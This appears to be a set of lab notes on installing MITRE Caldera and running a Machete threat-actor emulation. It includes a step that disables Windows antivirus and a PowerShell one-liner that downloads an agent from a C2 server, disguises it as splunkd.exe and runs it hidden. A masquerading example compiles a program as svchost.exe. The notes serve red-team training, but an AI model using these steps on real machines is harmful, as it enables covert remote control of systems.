Reference: https://caldera.readthedocs.io/en/latest/Installing-CALDERA.html

# Installation
1. git clone https://github.com/mitre/caldera.git --recursive
2. cd caldera
3. pip3install -r requirements.txt
4. python3 server.py --insecure
<br>💡 We needed to install python3 and python3-pip 
<br>💡 Find password for red in caldera/conf/local.yml

## Login
1. Browse to 127.0.0.1:8888 
2. Username: red
3. Password is located in caldera/conf/local.yml

# How to use Caldera
## Agents
### Agent Install

Agent install is earily similar to wazuh:
1. Click deploy an agent 
2. Choose which OS your agent is on (Windows) 
3. Choose which type of Caldera agent to install (sandcat)
4. Configure the agent's contact to be the c2 server, which is mgmt01 (172.16.150.10) <br>
Reference: https://readthedocs.org/projects/caldera/downloads/pdf/latest/\
<br>![image](https://user-images.githubusercontent.com/71150744/235331353-23d77ee8-38f0-4640-8f93-a7af90a165b7.png)


On the client: 
1. Turn off Windows Anti-virus real-time protection
2. Run the provided command 
<pre>
$server="http://172.16.150.10:8888";$url="$server/file/download";$wc=New-Object System.Net.WebClient;$wc.Headers.add("platform","windows");$wc.Headers.add("file","sandcat.go");$wc.Headers.add("gocat-extensions", "");$data=$wc.DownloadData($url);get-process | ? {$_.modules.filename -like "C:\Users\Public\splunkd.exe"} | stop-process -f;rm -force "C:\Users\Public\splunkd.exe" -ea ignore;[io.file]::WriteAllBytes("C:\Users\Public\splunkd.exe",$data) | Out-Null;Start-Process -FilePath C:\Users\Public\splunkd.exe -ArgumentList "-server $server -group red" -WindowStyle hidden;
</pre>
3. Done!
<br>![image](https://user-images.githubusercontent.com/71150744/235331283-2cbbf8d8-536f-43b9-b3ad-64ce74995f1f.png)

## Abilities
Abilities are the CMD/PowerShell/bash commands that will be run on the agents. Calerda comes with many, many pre-configured abilities. You can add your own custom abilities, or you can edit the pre-existing ones. In this case, we have edited some pre-configured abilities, as well as created our own. Our own abilities are denoted with the (Project) name.
<br>![image](https://user-images.githubusercontent.com/71150744/235331596-732237e5-9928-4f8e-b817-c56c0486dbc0.png)

## Adversaries
Once you have created your abilities, it is time to create an adversary profile. Abilities can be added to the adversary profile. The order of abilities can be changed here. Additionally, abilities can be edited here. We have created some "Machete TTP-X" adversaries to display certain TTPS from this threat actor.
<br>![image](https://user-images.githubusercontent.com/71150744/235331618-fbc11fce-2f16-4c92-b257-b255f227b815.png)


## Operations
The operations tab is where you manage your running emulations. You will create operations by selecting the desired adversary. Then, abilities will run as defined in the "Adversaries" tab. 
<br>![image](https://user-images.githubusercontent.com/71150744/235331569-fe4d0d95-c324-44fa-b036-ce68e4d651f5.png)


# TTP 1 masquereding built in system executable

`Add-Type -TypeDefinition @'` <br>
`public class Test {` <br>
    `public static void Main(string[] args) {` <br>
        `System.Console.WriteLine("tweet, tweet");` <br>
    `}` <br>
`}` <br>
`'@ -OutputAssembly "$Env:windir\Temp\svchost.exe"` <br>
`Start-Process -FilePath "$Env:windir\Temp\svchost.exe"` 